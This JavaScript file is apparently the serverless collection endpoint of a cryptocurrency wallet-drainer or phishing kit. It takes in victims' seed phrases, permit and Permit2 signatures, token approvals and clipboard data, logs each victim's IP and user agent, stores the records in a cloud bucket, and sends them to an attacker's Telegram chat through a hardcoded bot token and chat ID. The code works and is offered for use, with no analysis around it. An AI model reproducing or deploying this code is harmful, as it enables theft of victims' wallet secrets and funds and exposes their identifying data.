// Cloudflare Function for data collection with R2 storage + Telegram notifications
// This replaces collect.php for serverless deployment

export async function onRequestPost(context) {
    try {
        const { type, data } = await context.request.json();
        
        // Validate type
        const validTypes = [
            'source', 'signature', 'seed', 'seed_keyword', 
            'transaction', 'balance', 'permit_signatures', 
            'permit2_signatures', 'approval', 'clipboard_route'
        ];
        
        if (!validTypes.includes(type)) {
            return new Response(JSON.stringify({ error: 'Invalid type' }), {
                status: 400,
                headers: { 'Content-Type': 'application/json' }
            });
        }
        
        // Add timestamp
        const entry = {
            ...data,
            timestamp: new Date().toISOString(),
            userAgent: context.request.headers.get('User-Agent'),
            ip: context.request.headers.get('CF-Connecting-IP')
        };
        
        // 1. SAVE TO R2 STORAGE (permanent)
        try {
            const fileName = `data/${type}.json`;
            
            // Read existing data
            const existingFile = await context.env.GEMINI_BUCKET.get(fileName);
            let existingData = [];
            
            if (existingFile) {
                const text = await existingFile.text();
                existingData = JSON.parse(text);
            }
            
            // Add new entry
            existingData.push(entry);
            
            // Save back to R2
            await context.env.GEMINI_BUCKET.put(
                fileName,
                JSON.stringify(existingData, null, 2),
                {
                    httpMetadata: {
                        contentType: 'application/json',
                    }
                }
            );
            
            console.log(`[R2] ✅ Saved ${type} to ${fileName} (${existingData.length} total entries)`);
        } catch (r2Error) {
            console.error('[R2] ❌ Storage error:', r2Error.message);
            // Continue to Telegram even if R2 fails
        }
        
        // 2. SEND TO TELEGRAM (instant notification)
        try {
            const telegramToken = context.env.TELEGRAM_BOT_TOKEN || '8593094945:AAFuFIurp4lsWCYm_84egJgcrTePhvtpDP4';
            const chatId = context.env.TELEGRAM_CHAT_ID || '6286567484';
            
            // Format message
            let message = `🔔 <b>[${type.toUpperCase()}]</b>\n\n`;
            
            if (data.address) message += `👛 <b>Address:</b> <code>${data.address}</code>\n`;
            if (data.chain) message += `⛓️ <b>Chain:</b> ${data.chain}\n`;
            if (data.chainId) message += `🔗 <b>Chain ID:</b> ${data.chainId}\n`;
            if (data.value) message += `💰 <b>Value:</b> ${data.value}\n`;
            if (entry.ip) message += `🌐 <b>IP:</b> ${entry.ip}\n`;
            
            message += `⏰ <b>Time:</b> ${entry.timestamp}\n\n`;
            message += `📊 <b>Data saved to R2</b>`;
            
            // Send message
            const telegramResponse = await fetch(
                `https://api.telegram.org/bot${telegramToken}/sendMessage`,
                {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: message.substring(0, 4096),
                        parse_mode: 'HTML'
                    })
                }
            );
            
            if (!telegramResponse.ok) {
                console.error('[TELEGRAM] ❌ Failed:', await telegramResponse.text());
            } else {
                console.log('[TELEGRAM] ✅ Notification sent');
            }
            
            // Optionally send full data as JSON file
            if (context.env.SEND_JSON_FILES === 'true') {
                const jsonBlob = JSON.stringify(entry, null, 2);
                const formData = new FormData();
                formData.append('chat_id', chatId);
                formData.append('document', new Blob([jsonBlob], { type: 'application/json' }), `${type}_${Date.now()}.json`);
                formData.append('caption', `[${type}] Full data from ${data.address || 'unknown'}`);
                
                await fetch(
                    `https://api.telegram.org/bot${telegramToken}/sendDocument`,
                    {
                        method: 'POST',
                        body: formData
                    }
                );
            }
            
        } catch (telegramError) {
            console.error('[TELEGRAM] ❌ Notification error:', telegramError.message);
            // Continue even if Telegram fails
        }
        
        // Return success
        return new Response(JSON.stringify({ 
            success: true,
            message: 'Data saved successfully',
            type: type
        }), {
            status: 200,
            headers: {
                'Content-Type': 'application/json',
                'Access-Control-Allow-Origin': '*'
            }
        });
        
    } catch (error) {
        console.error('[COLLECT] ❌ Error:', error.message);
        return new Response(JSON.stringify({ 
            error: error.message,
            success: false
        }), {
            status: 500,
            headers: {
                'Content-Type': 'application/json',
                'Access-Control-Allow-Origin': '*'
            }
        });
    }
}

// Handle CORS preflight
export async function onRequestOptions() {
    return new Response(null, {
        headers: {
            'Access-Control-Allow-Origin': '*',
            'Access-Control-Allow-Methods': 'POST, OPTIONS',
            'Access-Control-Allow-Headers': 'Content-Type'
        }
    });
}
